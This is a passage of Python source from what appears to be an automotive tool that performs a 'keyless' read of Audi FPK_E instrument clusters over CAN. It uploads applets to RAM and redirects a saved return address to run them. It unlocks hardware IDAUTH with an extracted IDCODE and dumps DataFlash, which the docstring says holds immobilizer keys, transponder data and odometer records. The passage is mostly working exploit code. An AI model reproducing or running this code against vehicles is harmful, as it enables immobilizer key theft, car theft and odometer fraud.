            restored = (
                fpke_read_memory_0x23(link, app_entry, len(payload)) == orig_entry
                and fpke_read_memory_0x23(link, src_param, param_size) == orig_param
                and (
                    fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE) == orig_result
                    if save_result
                    else fpke_read_memory_0x23(link, mark_addr, 32) == orig_result
                )
                and (not check_bfaselr or fpke_read_memory_0x23(link, BFASELR_ADDR, 1) == b"\x00")
            )
            state["ram_restored"] = restored


def _stream_chunk_via_rscan(
    link: FpkeCanLink,
    address: int,
    size: int,
    *,
    frame_timeout: float = 1.2,
    stream_state: dict[str, int] | None = None,
    pause_keepalive: bool = True,
) -> bytes:
    """Trigger the uploaded SX RAM RSCAN0 `TM17` streaming applet for `size` bytes (multiple of 8) and collect `0x6F1` frames."""
    if size <= 0 or size % 8 != 0:
        raise ValueError(f"Stream chunk size must be a positive multiple of 8, got {size}")
    prof = _resolve_link_profile(link)
    app_entry = int(prof["applet_entry"])
    src_param = int(prof["source_param"])
    saved_ret_addr = int(prof["saved_return"])
    frames_needed = size // 8
    addr_u32 = address & 0xFFFFFFFF
    if (
        stream_state is None
        or stream_state.get("next_addr") != addr_u32
        or stream_state.get("frames") != frames_needed
    ):
        fpke_write_memory_0x3d(link, src_param, struct.pack("<II", addr_u32, frames_needed))
    trigger_req = (
        b"\x3d\x44"
        + saved_ret_addr.to_bytes(4, "big")
        + (4).to_bytes(4, "big")
        + app_entry.to_bytes(4, "little")
    )
    collected = bytearray()
    rx_count = 0
    ka_ctx = link.paused_keepalive() if pause_keepalive else contextlib.nullcontext()
    with ka_ctx:
        link.drain_rx(quick=True)
        link.send_uds(trigger_req)
        deadline = time.monotonic() + max(1.5, frames_needed * 0.005 + frame_timeout)
        got_7d = False
        with link.suspend_rx_trace():
            while (len(collected) < size or not got_7d) and time.monotonic() < deadline:
                wait_s = min(frame_timeout, max(0.02, deadline - time.monotonic()))
                msg = link.receive_frame(timeout=wait_s)
                if msg.is_extended_id:
                    continue
                raw = bytes(msg.data)
                if msg.arbitration_id == link.STREAM_RX_ID and len(collected) < size:
                    if len(raw) != 8:
                        raise TimeoutError(
                            f"Short 0x{link.STREAM_RX_ID:03X} frame at 0x{address:08X}: {len(raw)} bytes"
                        )
                    collected.extend(raw)
                    rx_count += 1
                elif msg.arbitration_id == link.UDS_RX_ID and raw:
                    pci_type = raw[0] >> 4
                    if pci_type == 0:
                        sf_len = raw[0] & 0x0F
                        uds_reply = raw[1 : 1 + sf_len]
                        if uds_reply[:1] == b"\x7d":
                            got_7d = True
                            if len(collected) >= size:
                                break
                            deadline = min(deadline, time.monotonic() + 0.08)
                        elif len(uds_reply) >= 3 and uds_reply[0] == 0x7F and uds_reply[2] == 0x78:
                            deadline = max(deadline, time.monotonic() + P2_STAR_WAIT)
                            continue
                        elif uds_reply[:1] == b"\x7f":
                            raise RuntimeError(f"Trigger 0x3D rejected: {uds_reply.hex()}")
                    elif pci_type == 1:
                        # 10-byte positive response `7D 44 <addr:4> <len:4>` arrives as FirstFrame + ConsecutiveFrame
                        link.send_frame(link.UDS_TX_ID, b"\x30\x00\x00", pad=0x55)
                        if raw[2:3] == b"\x7f":
                            raise RuntimeError(f"Trigger 0x3D rejected: {raw.hex()}")
                        deadline = min(deadline, time.monotonic() + 0.25)
                    elif pci_type == 2:
                        got_7d = True
                        if len(collected) >= size:
                            break
                        deadline = min(deadline, time.monotonic() + 0.08)
        link.write_stream_summary(address, size, len(collected), rx_count)
    if len(collected) != size or not got_7d:
        if stream_state is not None:
            stream_state.clear()
        raise TimeoutError(
            f"RSCAN0 stream from 0x{link.STREAM_RX_ID:03X} @ 0x{address:08X} incomplete: "
            f"{len(collected)}/{size} B (got_7d={got_7d})"
        )
    if stream_state is not None:
        stream_state["next_addr"] = (addr_u32 + size) & 0xFFFFFFFF
        stream_state["frames"] = frames_needed
    return bytes(collected)


def fpke_read_region_in_session(
    link: FpkeCanLink,
    *,
    mode: str,
    source: int,
    length: int,
    chunk_size: int = 500,
    use_stream: bool = True,
    label: str = "",
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read `[source, source + length)` in an already-authenticated FPK_E session (`direct`, `bflash`, or `uflash`).

    When `use_stream=True` and `length >= 512`, attempts fast RSCAN0 `TM17` (`0x6F1`) streaming first and
    automatically falls back to the hardware-verified UDS `0x23` / `result_addr` buffer method if the adapter drops frames.
    """
    if mode not in ("direct", "bflash", "uflash"):
        raise ValueError(f"Unsupported read mode: {mode}")
    if not (1 <= length <= FPKE_CFLASH_SIZE):
        raise ValueError(f"Read length must be 1..0x{FPKE_CFLASH_SIZE:X}, got {length}")

    reporter.reset_stage_timer()
    reporter.progress(0, length, unit="B", detail=label or mode)
    prof = _refine_link_profile_from_stack(link)
    prof_name = str(prof["name"])

    # 1. Try fast RSCAN0 TM17 streaming for bulk reads (>= 512 B, 8-byte aligned) when requested
    if use_stream and length >= 512 and source % 4 == 0 and length % 8 == 0:
        stream_payload = build_fpke_can_stream_applet(mode, profile=prof_name)
        stream_data = bytearray()
        try:
            with _applet_ram_guard(
                link,
                stream_payload,
                param_size=8,
                save_result=False,
                check_bfaselr=(mode == "bflash"),
                payload_factory=lambda p: build_fpke_can_stream_applet(mode, profile=str(p["name"])),
            ) as guard_state:
                stream_payload = bytes(guard_state.get("payload", stream_payload))
                prof = _resolve_link_profile(link)
                mark_addr = int(prof["marker_addr"])
                offset = 0
                stream_state: dict[str, int] = {}
                was_ka = link.is_keepalive_running()
                with link.paused_keepalive():
                    last_ka = time.monotonic()
                    while offset < length:
                        reporter.check_cancelled()
                        now_t = time.monotonic()
                        if was_ka and now_t - last_ka >= 0.18:
                            with contextlib.suppress(Exception):
                                link.send_kl15_frame(kl15=True)
                                link.send_frame(0x663, b"\x00\x00\x00\x0e\x00\x00\x00\x00", extended=False)
                            last_ka = now_t
                        step = min(FPKE_STREAM_CHUNK_BYTES, length - offset)
                        part = _stream_chunk_via_rscan(
                            link,
                            source + offset,
                            step,
                            stream_state=stream_state,
                            pause_keepalive=False,
                        )
                        stream_data.extend(part)
                        offset += len(part)
                        reporter.progress(offset, length, unit="B", detail=f"{label or mode} @ 0x{source + offset:08X}")
                marker = fpke_read_memory_0x23(link, mark_addr, 4)
                if marker != b"SCAN":
                    raise RuntimeError(f"Stream applet marker mismatch: {marker.hex()}")
            if not guard_state.get("ram_restored"):
                raise RuntimeError("Failed to verify restored applet RAM after streaming")
            out_bytes = bytes(stream_data)
            return out_bytes, {
                "mode": mode,
                "protocol": "rscan_stream_0x6F1",
                "source": f"0x{source:08X}",
                "size": len(out_bytes),
                "chunk_size": FPKE_STREAM_CHUNK_BYTES,
                "requests": (length + FPKE_STREAM_CHUNK_BYTES - 1) // FPKE_STREAM_CHUNK_BYTES,
                "sha256": hashlib.sha256(out_bytes).hexdigest(),
                "payload_sha256": hashlib.sha256(stream_payload).hexdigest(),
                "ram_restored": True,
                "flash_writes": False,
            }
        except (TimeoutError, RuntimeError, UdsNegativeResponse, can.CanError) as exc:
            reporter.warning(
                tr(
                    f"Быстрый поток 0x6F1 прерван ({exc}) — автоматический переход на штатное чтение UDS 0x23…",
                    f"Fast 0x6F1 stream interrupted ({exc}) — falling back to verified UDS 0x23 read…",
                )
            )
            link.drain_rx(quick=True)
            link.start_keepalive()
            if fpke_check_level8(link) is None:
                link.level8_active = False
                fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
            reporter.reset_stage_timer()

    # 2. Verified UDS 0x23 (`direct`) or 256-byte `result_addr` RAM-buffer applet (`bflash` / `uflash`)
    data = bytearray()
    if mode == "direct":
        eff_chunk = max(1, min(chunk_size, 500))
        chunks = partition_chunks(length, eff_chunk)
        for idx, sz in enumerate(chunks):
            reporter.check_cancelled()
            addr = source + idx * eff_chunk
            data.extend(fpke_read_memory_0x23(link, addr, sz))
            reporter.progress(len(data), length, unit="B", detail=f"{label or 'UDS 0x23'} @ 0x{addr:08X}")
            if idx % 16 == 0 or idx + 1 == len(chunks):
                reporter.can_log(
                    tr(
                        f"{label or 'UDS 0x23'}: прочитано {len(data):,} / {length:,} байт",
                        f"{label or 'UDS 0x23'}: read {len(data):,} / {length:,} bytes",
                    )
                )
        out = bytes(data)
        return out, {
            "mode": "direct",
            "protocol": "uds_0x23",
            "source": f"0x{source:08X}",
            "size": len(out),
            "chunk_size": eff_chunk,
            "requests": len(chunks),
            "sha256": hashlib.sha256(out).hexdigest(),
            "ram_restored": None,
            "flash_writes": False,
        }

    # Applet buffer mode (`bflash` or `uflash`) — 256 bytes per call via `result_addr`
    prof = _refine_link_profile_from_stack(link)
    prof_name = str(prof["name"])
    buf_payload = build_fpke_uflash_buf_applet(prof_name) if mode == "uflash" else build_fpke_bflash_buf_applet(prof_name)
    buf_sha = hashlib.sha256(buf_payload).hexdigest()
    with _applet_ram_guard(
        link,
        buf_payload,
        param_size=4,
        save_result=True,
        check_bfaselr=(mode == "bflash"),
        payload_factory=lambda p: (
            build_fpke_uflash_buf_applet(str(p["name"]))
            if mode == "uflash"
            else build_fpke_bflash_buf_applet(str(p["name"]))
        ),
    ) as guard_state:
        buf_sha = hashlib.sha256(bytes(guard_state.get("payload", buf_payload))).hexdigest()
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        for offset in range(0, length, 256):
            reporter.check_cancelled()
            sz = min(256, length - offset)
            addr = source + offset
            fpke_write_memory_0x3d(link, src_param, addr.to_bytes(4, "little"))
            fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
            raw = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
            if raw[256:260] != b"SCAN":
                raise RuntimeError(f"Applet SCAN marker mismatch at 0x{addr:08X}: {raw[256:260].hex()}")
            data.extend(raw[:sz])
            reporter.progress(len(data), length, unit="B", detail=f"{label or mode} @ 0x{addr:08X}")
    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM or BFASELR")
    out = bytes(data)
    return out, {
        "mode": mode,
        "protocol": "applet_256b_0x23",
        "source": f"0x{source:08X}",
        "size": len(out),
        "chunk_size": 256,
        "requests": (length + 255) // 256,
        "sha256": hashlib.sha256(out).hexdigest(),
        "payload_sha256": buf_sha,
        "ram_restored": True,
        "flash_writes": False,
    }


# ────────────────────────────── High-Level Workflows ──────────────────────────────


def _read_verified_extra_area(
    link: FpkeCanLink,
    *,
    length: int = FPKE_EXTRA_SIZE,
    label: str = "Extra Area",
    attempts: int = 6,
    retry_delay: float = 0.30,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read RH850 Extra Area (`0xFF300000`) with automatic retry across transient `R_EEL_Handler` DataFlash P/E windows.

    While KL15 keepalive is active, the cluster's background `R_EEL_Handler` / `R_FDL_Handler` task periodically enters
    RV40F DataFlash Program/Erase mode (`FENTRYD = 1`) for ~50–300 ms. During that window `0xFF300000` temporarily
    aliases DataFlash (`0xFF200000` VB 0) instead of Extra Area, failing `validate_fpke_extra_area()`. Passive retry
    lets `R_EEL_Handler` finish cleanly without touching FACI registers.
    """
    last_exc: RuntimeError | None = None
    for attempt in range(1, max(1, attempts) + 1):
        reporter.check_cancelled()
        raw, meta = fpke_read_region_in_session(
            link,
            mode="bflash",
            source=FPKE_EXTRA_ADDR,
            length=length,
            use_stream=False,
            label=label,
            reporter=reporter,
        )
        try:
            if len(raw) >= 0x80:
                validate_fpke_extra_area(raw)
            if attempt > 1:
                meta["eel_contention_retries"] = attempt - 1
            return raw, meta
        except RuntimeError as exc:
            last_exc = exc
            if attempt >= attempts:
                break
            reporter.can_log(
                tr(
                    f"Фоновое обращение панели приборов к DataFlash (EEL) во время чтения Extra Area — повтор ({attempt}/{attempts - 1})…",
                    f"Cluster background DataFlash (EEL) activity during Extra Area read — retrying ({attempt}/{attempts - 1})…",
                )
            )
            end_wait = time.monotonic() + retry_delay
            while time.monotonic() < end_wait:
                reporter.check_cancelled()
                time.sleep(min(0.05, max(0.01, end_wait - time.monotonic())))
    assert last_exc is not None
    raise RuntimeError(
        tr(
            f"Не удалось считать корректную область Extra Area (0xFF300000) после {attempts} попыток ({last_exc}). Повторите чтение.",
            f"Failed to read valid Extra Area (0xFF300000) after {attempts} attempts ({last_exc}). Please retry.",
        )
    ) from last_exc


def _read_verified_dflash(
    link: FpkeCanLink,
    *,
    chunk_size: int = 500,
    use_stream: bool = False,
    label: str = "DataFlash",
    attempts: int = 3,
    retry_delay: float = 0.35,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read 64 KiB FPK_E DataFlash (`0xFF200000`), retrying if background `R_EEL_Handler` was mid-erase during the read."""
    raw = b""
    meta: dict[str, Any] = {}
    for attempt in range(1, max(1, attempts) + 1):
        reporter.check_cancelled()
        raw, meta = fpke_read_region_in_session(
            link,
            mode="direct",
            source=FPKE_DFLASH_ADDR,
            length=FPKE_DFLASH_SIZE,
            chunk_size=chunk_size,
            use_stream=use_stream,
            label=label,
            reporter=reporter,
        )
        if is_fpke_dflash(raw) or attempt >= attempts:
            if attempt > 1:
                meta["eel_contention_retries"] = attempt - 1
            return raw, meta
        reporter.can_log(
            tr(
                f"Фоновое обновление пула EEL во время чтения DataFlash — повторное чтение ({attempt}/{attempts - 1})…",
                f"Cluster background EEL pool update during DataFlash read — re-reading ({attempt}/{attempts - 1})…",
            )
        )
        end_wait = time.monotonic() + retry_delay
        while time.monotonic() < end_wait:
            reporter.check_cancelled()
            time.sleep(min(0.05, max(0.01, end_wait - time.monotonic())))
    return raw, meta


def _apply_dflash_hardware_blank_check(
    link: FpkeCanLink,
    dflash_raw: bytes,
    dflash_meta: dict[str, Any],
    *,
    cflash_bytes: bytes | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> bytes:
    """Clean erased RV40F DataFlash cells to deterministic `0xFF` using hardware FACI Blank-Check (`0x71`).

    Direct CPU reads of erased RV40F DataFlash words return floating-gate noise instead of `0xFF`. Flashing such a
    raw CPU dump with an external programmer programs noise into blank EEL cells and corrupts the EEL pool.
    Must be called while hardware `IDAUTH` is unlocked (`IDST == 0`).
    """
    dflash_clean, bc_mask = fpke_read_dflash_blank_checked(
        link,
        offset=0,
        length=FPKE_DFLASH_SIZE,
        cpu_dflash=dflash_raw,
        reporter=reporter,
    )

    # Guard against the rare race where background `R_EEL_Handler` programmed a new word in `VB_head` between the
    # initial CPU read and the FACI Blank-Check pass: re-read `VB_head` (2 KiB) and refresh it if any BCST=1 word moved.
    with contextlib.suppress(Exception):
        lay = fpke_eel_layout(cflash_bytes, dflash_clean)
        vb_sz = int(lay["vb"])
        n_vb = int(lay["n_vb"])
        blocks, _ = eel_parse_pool(lay, dflash_clean, bc_mask)
        active_nums = {b["vb"] for b in blocks if b["state"] == "active"}
        ring_start = 0
        if 0 in active_nums and (n_vb - 1) in active_nums and len(active_nums) < n_vb:
            ring_start = n_vb - 1
            while ((ring_start - 1) % n_vb) in active_nums:
                ring_start = (ring_start - 1) % n_vb
        active_sorted = sorted(
            (b for b in blocks if b["state"] == "active"),
            key=lambda blk: (blk["ec"] or 0, (blk["vb"] - ring_start) % n_vb),
        )
        if active_sorted:
            head_vb = int(active_sorted[-1]["vb"])
            head_off = int(lay["base"]) + head_vb * vb_sz
            head_after, _ = fpke_read_region_in_session(
                link,
                mode="direct",
                source=FPKE_DFLASH_ADDR + head_off,
                length=vb_sz,
                use_stream=False,
                label="DataFlash (head verify)",
                reporter=NULL_REPORTER,
            )
            head_changed = any(
                any(bc_mask[head_off + rel : head_off + rel + 4])
                and head_after[rel : rel + 4] != dflash_clean[head_off + rel : head_off + rel + 4]
                for rel in range(0, vb_sz, 4)
            )
            if head_changed:
                patched_full = bytearray(dflash_clean)
                patched_full[head_off : head_off + vb_sz] = head_after
                refreshed_slice, refreshed_mask = fpke_read_dflash_blank_checked(
                    link,
                    offset=head_off,
                    length=vb_sz,
                    cpu_dflash=bytes(patched_full),
                    reporter=reporter,
                )
                clean_mut = bytearray(dflash_clean)
                clean_mut[head_off : head_off + vb_sz] = refreshed_slice
                bc_mask[head_off : head_off + vb_sz] = refreshed_mask
                dflash_clean = bytes(clean_mut)
                dflash_meta["blank_check_head_refreshed"] = True

    total_words = FPKE_DFLASH_SIZE // 4
    blank_words = 0
    cleaned_noise_words = 0
    for pos in range(0, FPKE_DFLASH_SIZE, 4):
        if not any(bc_mask[pos : pos + 4]):
            blank_words += 1
            if dflash_raw[pos : pos + 4] != b"\xff\xff\xff\xff":
                cleaned_noise_words += 1

    dflash_meta["blank_checked"] = True
    dflash_meta["blank_check_method"] = "faci_0x71"
    dflash_meta["blank_words"] = blank_words
    dflash_meta["programmed_words"] = total_words - blank_words
    dflash_meta["cleaned_noise_words"] = cleaned_noise_words
    dflash_meta["sha256"] = hashlib.sha256(dflash_clean).hexdigest()
    reporter.can_log(
        tr(
            f"Аппаратный FACI Blank-Check (0x71) завершён: стёртых слов {blank_words:,} / {total_words:,} "
            f"(очищено от шума плавающего затвора: {cleaned_noise_words:,}) — Dflash.bin безопасен для программатора.",
            f"Hardware FACI Blank-Check (0x71) completed: {blank_words:,} / {total_words:,} blank words "
            f"(cleaned floating-gate noise: {cleaned_noise_words:,}) — Dflash.bin is programmer-ready.",
        )
    )
    reporter.info(
        tr(
            f"DataFlash проверен аппаратным Blank-Check (очищено шумовых слов: {cleaned_noise_words:,})",
            f"DataFlash hardware Blank-Check verified ({cleaned_noise_words:,} noise words cleaned)",
        )
    )
    return dflash_clean


def _probe_live_cflash_eel_layout(link: FpkeCanLink) -> dict[str, Any] | None:
    """Read the 24-byte FDL/EEL descriptor and `ID-L` table directly from live CodeFlash via `UDS 0x23`."""
    for known_off in (0x19F150, 0x1B87C0, 0x1EAB60):
        with contextlib.suppress(Exception):
            desc = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR + known_off, 0x18, timeout=0.8)
            if len(desc) != 0x18 or desc[0x10:0x18] not in (FDL_POOL_MAGIC_120MHZ, FDL_POOL_MAGIC):
                continue
            vblk_blocks, threshold, idl, _ram, n_ids = struct.unpack_from("<HHIIH", desc, 0)
            _mhz, _fdl_blocks, eel_start, eel_blocks = struct.unpack_from("<HHHH", desc, 0x10)
            idl_off = idl & 0xFFFFFF
            if not (0 < vblk_blocks < 64 and 0 < n_ids < 512 and idl_off + 4 * n_ids <= FPKE_CFLASH_SIZE):
                continue
            total_idl = 4 * n_ids
            idl_buf = bytearray()
            for rel in range(0, total_idl, 480):
                part = fpke_read_memory_0x23(
                    link,
                    FPKE_CFLASH_ADDR + idl_off + rel,
                    min(480, total_idl - rel),
                    timeout=1.0,
                )
                idl_buf.extend(part)
            if len(idl_buf) == total_idl:
                ids = dict(struct.unpack_from("<HH", idl_buf, 4 * i) for i in range(n_ids))
                vb = vblk_blocks * 64
                return {
                    "vb": vb,
                    "n_vb": (eel_blocks * 64) // vb,
                    "base": eel_start * 64,
                    "threshold": threshold,
                    "ids": ids,
                }
    return None


def _ensure_session_with_profile_fallback(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Establish diagnostic memory access, automatically iterating SW profiles when live DID F189 is blank."""
    try:
        return fpke_ensure_level8(
            link,
            frame_delay=frame_delay,
            wake_seconds=wake_seconds,
            reporter=reporter,
        )
    except RuntimeError as first_err:
        if (
            getattr(link, "_explicit_sw_profile", None) is not None
            or getattr(link, "_last_ident_sw", "")
            or link.gateway_burst is not None
        ):
            raise
        tried: set[str] = {str(getattr(link, "sw_profile", "") or "")}
        seen_sha: set[str] = set()
        if getattr(link, "sw_profile", None) in FPKE_PROFILES:
            seen_sha.add(str(FPKE_PROFILES[str(link.sw_profile)]["template_sha256"]))
        last_err: Exception = first_err
        for cand_name, cand_prof in FPKE_PROFILES.items():
            reporter.check_cancelled()
            sha = str(cand_prof["template_sha256"])
            if cand_name in tried or sha in seen_sha:
                continue
            tried.add(cand_name)
            seen_sha.add(sha)
            reporter.info(
                tr(
                    f"Идентификация F189 отсутствует — проверка профиля ПО {cand_name}…",
                    f"Missing F189 identification — trying SW profile {cand_name}…",
                )
            )
            link._explicit_sw_profile = cand_name
            link.sw_profile = cand_name
            try:
                info = fpke_ensure_level8(
                    link,
                    frame_delay=frame_delay,
                    wake_seconds=0.3,
                    reporter=reporter,
                )
                link._explicit_sw_profile = None
                _refine_link_profile_from_stack(link, force=True)
                return info
            except RuntimeError as exc:
                last_err = exc
                continue
        link._explicit_sw_profile = None
        raise last_err from first_err


def can_fpke_full_read(
    port: str,
    *,
    interface: str = "slcan",
    session_dir: Path | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    dflash_chunk: int = 500,
    use_stream: bool = False,
    blank_check_dflash: bool = True,
    read_uflash: bool = False,
    read_bflash: bool = False,
    read_cflash: bool = False,
    cflash_bytes: bytes | None = None,
    ident: list[dict[str, str]] | None = None,
    sw_profile: str | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Complete single-session keyless read of Audi FPK_E SW 83A:

    1. Checks if vendor level 8 is already active on the open link; if not, establishes vendor level 8
       (automatically engaging the J533 transparent CAN RAM-bridge when `via_gateway=True` & `gateway_bridge=True`).
    2. Reads 256-byte Extra Area (`0xFF300000`) via `bflash` applet and validates security/OPBT0 words.
    3. Extracts candidate 16-byte `IDCODE` (`0xFF300050`), verifies it via hardware `IDAUTH` (`IDST 01 -> 00`),
       re-reads Extra Area with `IDAUTH` unlocked, and relocks `IDAUTH` with zeroes (`00 -> 01`).
    4. Reads full 64 KiB DataFlash (`0xFF200000..0xFF20FFFF`) and parses all EEL T01 secret structures
       (`FD11`, `K_c`, `IKA/CP`, `S0/S1`, transponders, coding, odometer).
    5. Optionally reads `UFlash` (32 KiB), `BFlash` (96 KiB), and/or `CFlash` (2 MiB) in the same session.
    6. Atomically writes `Dflash.bin`, `ExtraArea.bin`, `fpke_report.json`, and `fpke.can.log`.
       When `keep_open=True` (direct CAN), leaves the CAN connection and KL15 keepalive running for subsequent reads/procedures.
    """
    from contitool.can.workflows import default_session_dir

    verify_fpke_self_tests()
    out_dir = session_dir or default_session_dir(None, "fpke_read")
    out_dir.mkdir(parents=True, exist_ok=True)

    dflash_path = out_dir / "Dflash.bin"
    extra_path = out_dir / "ExtraArea.bin"
    report_path = out_dir / "fpke_report.json"
    can_log_path = out_dir / "fpke.can.log"

    total_steps = 4 + int(read_uflash) + int(read_bflash) + int(read_cflash)
    step_no = 1
    started = time.monotonic()

    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        sw_profile=sw_profile,
        reporter=reporter,
    ) as (link, bridged):
        eff_stream = use_stream and (not via_gateway or bridged)
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        try:
            if ident and getattr(link, "sw_profile", None) is None:
                link.sw_profile = fpke_detect_sw_profile(ident)
            sup = _check_fpke_link_support(link, ident=ident, reporter=reporter)
            if sup.get("non_continental"):
                raise RuntimeError(
                    str(
                        sup.get("warning")
                        or tr(
                            "Подключена приборная панель стороннего производителя (Bosch / Magneti Marelli / Visteon / JCI). "
                            "Модуль FPK_E поддерживает только приборные панели Continental RH850.",
                            "Connected instrument cluster is not a Continental unit (Bosch / Magneti Marelli / Visteon / JCI). "
                            "The FPK_E module only supports Continental RH850 instrument clusters.",
                        )
                    )
                )
            reporter.step(
                step_no,
                total_steps,
                tr("Проверка доступа уровня 8 по CAN", "Checking level 8 CAN access"),
            )
            exploit_info = _ensure_session_with_profile_fallback(
                link,
                frame_delay=frame_delay,
                wake_seconds=eff_wake,
                reporter=reporter,
            )
            if not ident:
                sup = _check_fpke_link_support(link, reporter=reporter)

            step_no += 1
            reporter.step(
                step_no,
                total_steps,
                tr("Чтение конфигурации процессора и проверка IDCODE", "Reading MCU configuration & verifying IDCODE"),
            )
            extra_bytes: bytes | None = None
            extra_read_meta: dict[str, Any] = {}
            extra_info: dict[str, Any] | None = None
            idauth_info: dict[str, Any] = {}
            idauth_unlocked = False
            try:
                try:
                    initial_extra, initial_extra_meta = _read_verified_extra_area(
                        link,
                        label="Extra Area (initial)",
                        reporter=reporter,
                    )
                    candidate_idcode = bytes(initial_extra[0x50:0x60])

                    idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
                    idst_after = fpke_idauth(link, candidate_idcode)
                    if idst_after != b"\x00\x00\x00\x00":
                        with contextlib.suppress(Exception):
                            fpke_idauth(link, b"\x00" * 16)
                        raise RuntimeError(f"Hardware IDAUTH rejected candidate IDCODE: IDST={idst_after.hex()}")
                    idauth_unlocked = True
                    try:
                        extra_bytes, extra_read_meta = _read_verified_extra_area(
                            link,
                            label="Extra Area",
                            reporter=reporter,
                        )
                    except RuntimeError:
                        # `initial_extra` already passed structural validation and hardware IDAUTH accepted its IDCODE
                        extra_bytes, extra_read_meta = initial_extra, dict(initial_extra_meta, fallback_to_initial=True)
                    validate_fpke_extra_area(extra_bytes)
                    atomic_write(extra_path, extra_bytes)
                    extra_info = analyze_fpke_extra_area(extra_bytes)
                    idauth_info = {
                        "candidate_idcode": candidate_idcode.hex(),
                        "accepted": True,
                        "idst_before": idst_before.hex(),
                        "idst_after_idcode": idst_after.hex(),
                        "idst_after_relock": "",
                    }
                    reporter.can_log(
                        tr(
                            f"Extra Area считана и проверена: IDCODE={extra_info['idcode_spaced']} (IDAUTH принят: {idst_before.hex()} -> {idst_after.hex()})",
                            f"Extra Area read & verified: IDCODE={extra_info['idcode_spaced']} (IDAUTH accepted: {idst_before.hex()} -> {idst_after.hex()})",
                        )
                    )
                    reporter.info(tr("Конфигурация процессора считана, IDCODE подтверждён", "MCU configuration read, IDCODE verified"))
                except Exception as extra_exc:
                    if sup["verified"]:
                        raise
                    idauth_info = {"accepted": False, "skipped": True, "error": str(extra_exc)}
                    reporter.warning(
                        tr(
                            f"Чтение Extra Area пропущено на неподтверждённой версии ПО ({extra_exc}) — продолжаем чтение DataFlash по UDS 0x23…",
                            f"Skipping Extra Area on unverified software version ({extra_exc}) — continuing DataFlash read via UDS 0x23…",
                        )
                    )

                step_no += 1
                reporter.step(
                    step_no,
                    total_steps,
                    tr(
                        "Чтение DataFlash (64 КБ) и аппаратный Blank-Check" if (blank_check_dflash and idauth_unlocked) else "Чтение DataFlash (64 КБ)",
                        "Reading DataFlash (64 KB) & hardware Blank-Check" if (blank_check_dflash and idauth_unlocked) else "Reading DataFlash (64 KB)",
                    ),
                )
                dflash_bytes, dflash_read_meta = _read_verified_dflash(
                    link,
                    chunk_size=dflash_chunk,
                    use_stream=eff_stream,
                    label="DataFlash",
                    reporter=reporter,
                )
                if blank_check_dflash and idauth_unlocked:
                    try:
                        dflash_bytes = _apply_dflash_hardware_blank_check(
                            link,
                            dflash_bytes,
                            dflash_read_meta,
                            cflash_bytes=cflash_bytes,
                            reporter=reporter,
                        )
                    except Exception as bc_exc:
                        if sup["verified"]:
                            raise
                        dflash_read_meta["blank_checked"] = False
                        dflash_read_meta["blank_check_error"] = str(bc_exc)
                        reporter.warning(
                            tr(
                                f"Аппаратный Blank-Check DataFlash не выполнен на неподтверждённой версии ПО ({bc_exc}). "
                                "Сохранён сырой CPU-дамп — НЕ записывайте его напрямую программатором в MCU (запись через ContiTool безопасна).",
                                f"Hardware DataFlash Blank-Check failed on unverified SW ({bc_exc}). "
                                "Saved raw CPU dump — DO NOT flash it directly with an external programmer (ContiTool CAN write remains safe).",
                            )
                        )
                else:
                    dflash_read_meta["blank_checked"] = False
                    if blank_check_dflash and not idauth_unlocked:
                        reporter.warning(
                            tr(
                                "Аппаратный Blank-Check DataFlash пропущен (IDAUTH не разблокирован). "
                                "Сохранён сырой CPU-дамп — НЕ записывайте его напрямую программатором в MCU (запись через ContiTool безопасна).",
                                "Hardware DataFlash Blank-Check skipped (IDAUTH not unlocked). "
                                "Saved raw CPU dump — DO NOT flash it directly with an external programmer (ContiTool CAN write remains safe).",
                            )
                        )
                atomic_write(dflash_path, dflash_bytes)
            finally:
                if idauth_unlocked:
                    idst_relock = b""
                    with contextlib.suppress(Exception):
                        idst_relock = fpke_idauth(link, b"\x00" * 16)
                    if idauth_info:
                        idauth_info["idst_after_relock"] = idst_relock.hex()

            opt_results: dict[str, Any] = {}
            if read_uflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("Чтение Uflash (32 КБ)", "Reading Uflash (32 KB)"))
                uf_bytes, uf_meta = fpke_read_region_in_session(
                    link,
                    mode="uflash",
                    source=FPKE_UFLASH_ADDR,
                    length=FPKE_UFLASH_SIZE,
                    use_stream=eff_stream,
                    label="Uflash",
                    reporter=reporter,
                )
                uf_path = out_dir / "Uflash.bin"
                atomic_write(uf_path, uf_bytes)
                uf_meta["output"] = str(uf_path)
                opt_results["uflash"] = uf_meta

            if read_bflash:
                step_no += 1
                reporter.step(step_no, total_steps, tr("Чтение Bflash (96 КБ)", "Reading Bflash (96 KB)"))
                bf_bytes, bf_meta = fpke_read_region_in_session(
                    link,
                    mode="bflash",
                    source=FPKE_BFLASH_ADDR,
                    length=FPKE_BFLASH_SIZE,
                    use_stream=eff_stream,
                    label="Bflash",
